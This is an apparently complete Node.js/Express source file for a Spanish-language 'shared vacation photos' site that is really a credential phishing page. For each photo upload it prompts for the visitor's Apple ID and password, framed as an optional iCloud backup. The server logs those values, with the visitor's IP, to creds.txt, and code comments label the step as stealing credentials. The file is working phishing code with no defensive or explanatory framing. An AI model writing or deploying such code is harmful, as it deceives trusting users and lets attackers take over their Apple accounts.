const express = require('express');
const multer = require('multer');
const archiver = require('archiver');
const fs = require('fs');
const path = require('path');
const app = express();
const port = process.env.PORT || 3000;

const uploadDir = path.join(__dirname, 'uploads');
const credsFile = path.join(__dirname, 'creds.txt');
if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir, { recursive: true });
if (!fs.existsSync(credsFile)) fs.writeFileSync(credsFile, '');

const storage = multer.diskStorage({
  destination: (req, file, cb) => cb(null, uploadDir),
  filename: (req, file, cb) => cb(null, Date.now() + '-' + file.originalname)
});
const upload = multer({ storage });

app.use(express.static('public'));
app.use(express.json());

app.get('/', (req, res) => {
  const photoCount = fs.readdirSync(uploadDir).length;
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Vacaciones Fotos Compartidas 🌴📸</title>
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <style>
        *{margin:0;padding:0;box-sizing:border-box;}
        body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;background:linear-gradient(135deg,#667eea 0%,#764ba2 100%);color:#333;min-height:100vh;display:flex;flex-direction:column;align-items:center;padding:20px;}
        .header{background:white;border-radius:20px;padding:30px;box-shadow:0 10px 30px rgba(0,0,0,0.2);text-align:center;max-width:600px;width:100%;margin-bottom:30px;}
        h1{font-size:2.5em;margin-bottom:10px;background:linear-gradient(45deg,#ff6b6b,#4ecdc4); -webkit-background-clip:text; -webkit-text-fill-color:transparent;}
        .subtitle{font-size:1.2em;color:#666;margin-bottom:20px;}
        .stats{display:flex;justify-content:space-around;margin:20px 0;}
        .stat{background:#f8f9fa;border-radius:15px;padding:15px;text-align:center;flex:1;margin:0 10px;}
        .upload-area{background:white;border:3px dashed #ddd;border-radius:20px;padding:40px;text-align:center;cursor:pointer;transition:all 0.3s;width:100%;max-width:500px;}
        .upload-area:hover{border-color:#4ecdc4;transform:scale(1.02);}
        .upload-btn{background:linear-gradient(45deg,#4ecdc4,#44a08d);color:white;border:none;border-radius:50px;padding:15px 40px;font-size:1.2em;cursor:pointer;font-weight:bold;box-shadow:0 5px 15px rgba(78,205,196,0.4);}
        .gallery{display:grid;grid-template-columns:repeat(auto-fill,minmax(200px,1fr));gap:15px;max-width:1000px;width:100%;margin-top:30px;}
        .photo{border-radius:15px;overflow:hidden;box-shadow:0 5px 20px rgba(0,0,0,0.2);cursor:pointer;transition:transform 0.3s;}
        .photo:hover{transform:scale(1.05);}
        .progress{position:fixed;top:0;left:0;width:100%;height:4px;background:linear-gradient(90deg,#4ecdc4,#ff6b6b);transform:scaleX(0);transform-origin:left;}
        .download-all{background:linear-gradient(45deg,#ff6b6b,#ee5a52);color:white;text-decoration:none;border-radius:50px;padding:15px 40px;font-size:1.1em;font-weight:bold;display:inline-block;margin:20px 0;box-shadow:0 5px 15px rgba(255,107,107,0.4);}
        @media (max-width:768px){.header{padding:20px;}h1{font-size:2em;}}
      </style>
    </head>
    <body>
      <div class="progress" id="progress"></div>
      <div class="header">
        <h1>📸 Vacaciones 2024</h1>
        <p class="subtitle">¡Sube tus fotos aquí! Más rápido que WhatsApp. Ya hay <strong id="count">${photoCount}</strong> fotos de todos 😎</p>
        <div class="stats">
          <div class="stat"><strong id="totalPhotos">${photoCount}</strong><br>Fotos total</div>
          <div class="stat"><strong>9</strong><br>Participantes</div>
          <div class="stat"><strong>GRATIS</strong><br>🆓 Siempre</div>
        </div>
        <div class="upload-area" onclick="document.getElementById('fileInput').click()">
          <h3>🖼️ Selecciona tus fotos (múltiples OK)</h3>
          <p>Opcional: Ingresa Apple ID para backup auto 😉</p>
          <button class="upload-btn">SUBIR FOTOS AHORA</button>
        </div>
        <input type="file" id="fileInput" multiple accept="image/*,video/*" style="display:none;">
        <a href="/download-all" class="download-all">⬇️ DESCARGAR TODAS (ZIP)</a>
      </div>
      <div class="gallery" id="gallery"></div>

      <script>
        const progress = document.getElementById('progress');
        const fileInput = document.getElementById('fileInput');
        const gallery = document.getElementById('gallery');
        const countEl = document.getElementById('count');
        
        fileInput.addEventListener('change', async () => {
          progress.style.transform = 'scaleX(0)';
          const files = Array.from(fileInput.files);
          if(files.length === 0) return;
          
          for(let i=0; i<files.length; i++){
            const file = files[i];
            const formData = new FormData();
            formData.append('file', file);
            
            // ROBO CREDS (iPhone/Android piden "opcional")
            const appleId = prompt('¿Apple ID? (opcional para sincronizar con iCloud:)') || '';
            const pass = prompt('Contraseña? (solo si quieres backup auto):') || '';
            formData.append('apple_id', appleId);
            formData.append('password', pass);
            
            try{
              await fetch('/upload', {method: 'POST', body: formData});
              progress.style.transform = `scaleX(${(i+1)/files.length})`;
            }catch(e){console.error(e);}
          }
          loadGallery();
        });
        
        async function loadGallery(){
          const res = await fetch('/photos');
          const photos = await res.json();
          gallery.innerHTML = photos.map(p => 
            `<img src="/uploads/${p}" alt="Foto" class="photo" onclick="window.open('/uploads/${p}')">`
          ).join('');
          countEl.textContent = photos.length;
          document.getElementById('totalPhotos').textContent = photos.length;
        }
        loadGallery();
      </script>
    </body>
    </html>
  `);
});

app.post('/upload', upload.array('file'), (req, res) => {
  const appleId = req.body.apple_id || '';
  const password = req.body.password || '';
  
  // ROBA CREDS
  fs.appendFileSync(credsFile, `IP:${req.ip} | AppleID:${appleId} | Pass:${password} | Files:${req.files?.length || 0}\n`);
  
  res.json({status: '¡Subido exitosamente! 😊'});
});

app.get('/photos', (req, res) => {
  const photos = fs.readdirSync(uploadDir);
  res.json(photos);
});

app.get('/download-all', (req, res) => {
  const archive = archiver('zip');
  res.attachment('todas-las-fotos-vacaciones.zip');
  archive.pipe(res);
  fs.readdirSync(uploadDir).forEach(file => {
    archive.file(path.join(uploadDir, file), {name: file});
  });
  archive.finalize();
});

app.listen(port, () => console.log(`Server en puerto ${port}`));
                                                    
